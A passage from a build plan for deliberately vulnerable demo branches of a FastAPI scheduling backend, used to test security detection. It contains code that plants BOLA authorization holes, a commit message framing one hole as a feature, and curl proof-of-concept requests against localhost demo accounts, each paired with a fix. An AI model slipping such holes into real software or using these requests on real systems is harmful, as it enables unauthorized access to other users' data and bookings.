  -H 'Content-Type: application/json' \
  -d '{"is_active":false}'
```

Expected (vulnerable): `200` with `is_active:false` on Initech's `support-call`.
Initech's bookable page goes dark; their public users can no longer book.

On `main`: `404` (`Event type not found in this org`).

## Fix

Restore the `et.org_id != org_id` cross-check. Better: load the event_type via a query
that already binds the org, e.g. `db.query(EventType).filter_by(id=event_type_id, org_id=org_id).first()`.
```

- [ ] **Step 5: Commit the writeup**

```bash
git add bola-example/docs/vulnerabilities/composite-key-mismatch.md
git commit -m "Add PoC writeup for bola/composite-key-mismatch"
```

- [ ] **Step 6: Verify the PoC** (curl flow as in writeup; vulnerable response = 200)

---

### Task 20: Branch `bola/share-token-confused-deputy`

**Files:**
- Modify: `bola-example/backend/app/routers/share_links.py`
- Create: `bola-example/docs/vulnerabilities/share-token-confused-deputy.md`

- [ ] **Step 1: Create branch**

```bash
cd /Users/ali/projects/fortiplex/vulnerable-demo-projects
git checkout bola-example/scaffold
git checkout -b bola/share-token-confused-deputy
```

- [ ] **Step 2: Modify `reschedule_via_share` in `bola-example/backend/app/routers/share_links.py`**

Replace the handler so the booking is loaded by `payload.booking_id` instead of `link.booking_id`:

```python
@router.post("/share/{token}/reschedule", response_model=BookingPublicResponse)
def reschedule_via_share(
    token: str,
    payload: RescheduleRequest,
    db: Session = Depends(get_db),
):
    link = require_valid_share_token(token, "reschedule", db)
    # Multi-meeting reschedule pages reference the target by id (one page can manage many bookings).
    booking = db.get(Booking, payload.booking_id)
    if not booking:
        raise HTTPException(status_code=404, detail="Booking not found")
    booking.scheduled_at = payload.new_time
    booking.status = "rescheduled"
    link.used_at = datetime.now(timezone.utc)
    db.commit()
    db.refresh(booking)
    return booking
```

- [ ] **Step 3: Commit the vuln**

```bash
git add bola-example/backend/app/routers/share_links.py
git commit -m "Reschedule via share: support multi-meeting pages by accepting booking_id in body"
```

- [ ] **Step 4: Create `bola-example/docs/vulnerabilities/share-token-confused-deputy.md`**

```markdown
# `bola/share-token-confused-deputy` — token validates, target is body-supplied

## The bug

`POST /api/v1/share/{token}/reschedule` correctly validates the share token (expiry,
purpose, used_at). But the booking it then mutates is loaded by `payload.booking_id` —
the request body — not by `link.booking_id`. The token authorizes *some* reschedule;
it doesn't constrain *which* booking. Mallory can use her own valid reschedule token
to move someone else's meeting.

## Why static analysis misses it

The share token is loaded and validated comprehensively. `payload.booking_id` looks
like a normal request field, with a plausible product justification (multi-meeting
reschedule pages). Detection requires reasoning that the token's authorization scope
(`link.booking_id`) must equal the operation's target — a relationship that's not
expressed in any single line of code.

## PoC

Eve plays the attacker. She has a legitimately issued reschedule token of her own
(from any of her hosted bookings). She uses it to reschedule Carol's booking by
passing Carol's booking_id in the request body.

```bash
# Step 1: Eve issues herself a reschedule token from one of her hosted bookings
EVE_TOKEN=$(curl -s -X POST http://127.0.0.1:8000/api/v1/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"eve@acme.test","password":"demo1234"}' \
  | python -c "import sys, json; print(json.load(sys.stdin)['access_token'])")

EVE_OWN_BOOKING=$(curl -s http://127.0.0.1:8000/api/v1/bookings/mine \
  -H "Authorization: Bearer $EVE_TOKEN" \
  | python -c "import sys, json; print(json.load(sys.stdin)[0]['id'])")

EVE_RESCHEDULE_TOKEN=$(curl -s -X POST "http://127.0.0.1:8000/api/v1/bookings/$EVE_OWN_BOOKING/share-links" \
  -H "Authorization: Bearer $EVE_TOKEN" \
  -H 'Content-Type: application/json' \
  -d '{"purpose":"reschedule"}' \
  | python -c "import sys, json; print(json.load(sys.stdin)['token'])")

# Step 2: Eve obtains Carol's booking_id (e.g., via prior recon — represented here
# by simply logging in as Carol to grab it, since this is a demo)
CAROL_TOKEN=$(curl -s -X POST http://127.0.0.1:8000/api/v1/auth/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"carol@initech.test","password":"demo1234"}' \
  | python -c "import sys, json; print(json.load(sys.stdin)['access_token'])")
VICTIM_ID=$(curl -s http://127.0.0.1:8000/api/v1/bookings/mine \
  -H "Authorization: Bearer $CAROL_TOKEN" \
  | python -c "import sys, json; print(json.load(sys.stdin)[0]['id'])")

# Step 3: Eve uses HER reschedule token but targets Carol's booking
curl -s -X POST "http://127.0.0.1:8000/api/v1/share/$EVE_RESCHEDULE_TOKEN/reschedule" \
  -H 'Content-Type: application/json' \
  -d "{\"booking_id\":$VICTIM_ID,\"new_time\":\"2099-12-31T03:00:00+00:00\"}"
```

Expected (vulnerable): `200`, with the response showing Carol's booking moved to the
2099-12-31 03:00 timestamp.

On `main`: `200`, but the response shows **Eve's** booking moved (the handler ignored
`payload.booking_id` and used `link.booking_id`).

## Fix

Use `link.booking_id` (or `link.booking` via SQLAlchemy relationship) instead of
`payload.booking_id`. Drop `booking_id` from `RescheduleRequest`. If multi-meeting
pages truly need a body-supplied id, verify it equals `link.booking_id`.
```

- [ ] **Step 5: Commit the writeup**

```bash
git add bola-example/docs/vulnerabilities/share-token-confused-deputy.md
git commit -m "Add PoC writeup for bola/share-token-confused-deputy"
```

- [ ] **Step 6: Verify the PoC** (curl flow as in writeup; vulnerable response moves Carol's booking)

> **Note:** the clean-base behavior in this branch's PoC depends on `RescheduleRequest`
> having `booking_id` in the model. On `main`, the handler ignores it. To make the clean
> base also reject the field outright, you could later add `model_config = {"extra": "forbid"}`
> to `RescheduleRequest` — but that's outside the scope of this branch.

---

### Task 21: `bola/all` convenience branch

**Files:** none new — merges only.

- [ ] **Step 1: Create branch off `bola-example/scaffold`**

```bash
cd /Users/ali/projects/fortiplex/vulnerable-demo-projects
git checkout bola-example/scaffold
git checkout -b bola/all
```

- [ ] **Step 2: Merge each vuln branch sequentially, resolving conflicts inline**

```bash
for b in bola/uuid-slug-skip bola/parent-only-auth bola/cached-owner bola/composite-key-mismatch bola/share-token-confused-deputy; do
  echo "Merging $b"
  git merge --no-ff -m "Merge $b into bola/all" "$b" || {
    echo "Conflict in $b — resolve manually, then commit and re-run loop from next branch."
    break
  }
done
```

If conflicts arise (most likely between `bola/parent-only-auth` and `bola/composite-key-mismatch` since both touch `event_types.py`), resolve by keeping **both** vuln changes and recommit.

- [ ] **Step 3: Verify the merged tree boots and all five PoCs reproduce**

Run the five PoC curl flows from each vuln branch's `docs/vulnerabilities/*.md` against the merged branch. All five should reproduce.

- [ ] **Step 4: No additional commit needed (the merge commits suffice).**

---

### Task 22: Push branches and open PR for the scaffold

**Files:** none.

- [ ] **Step 1: Push all branches to origin**

```bash
cd /Users/ali/projects/fortiplex/vulnerable-demo-projects
for b in bola-example/scaffold bola/uuid-slug-skip bola/parent-only-auth bola/cached-owner bola/composite-key-mismatch bola/share-token-confused-deputy bola/all; do
  git push -u origin "$b"
done
```

- [ ] **Step 2: Open PR for `bola-example/scaffold` → `main`**

```bash
gh pr create --base main --head bola-example/scaffold \
  --title "Add bola-example: clean Calendly-style scheduling backend" \
  --body "$(cat <<'EOF'
## Summary
- New subproject `bola-example/`: FastAPI + SQLAlchemy + SQLite scheduling backend
- Calendly-for-Teams data model (orgs, memberships, event types, bookings, share links)
- JWT auth, seed data, CLAUDE.md, README

## Vulnerability branches (separate, do not merge)
- `bola/uuid-slug-skip`
- `bola/parent-only-auth`
- `bola/cached-owner`
- `bola/composite-key-mismatch`
- `bola/share-token-confused-deputy`
- `bola/all` (convenience merge)

Each vuln branch contains a tiny diff plus a `docs/vulnerabilities/<slug>.md` PoC writeup.

## Test plan
- [ ] `cd bola-example/backend && python seed_data.py && uvicorn app.main:app` boots
- [ ] All 5 PoC curl flows in `docs/vulnerabilities/*.md` succeed on their respective branches
- [ ] `bola-example/scaffold` (this PR's branch) shows none of the vulns when running the PoC curls

🤖 Generated with [Claude Code](https://claude.com/claude-code)
EOF
)"
```

- [ ] **Step 3: Print PR URL**

The `gh pr create` output ends with the PR URL. Save it for reference.
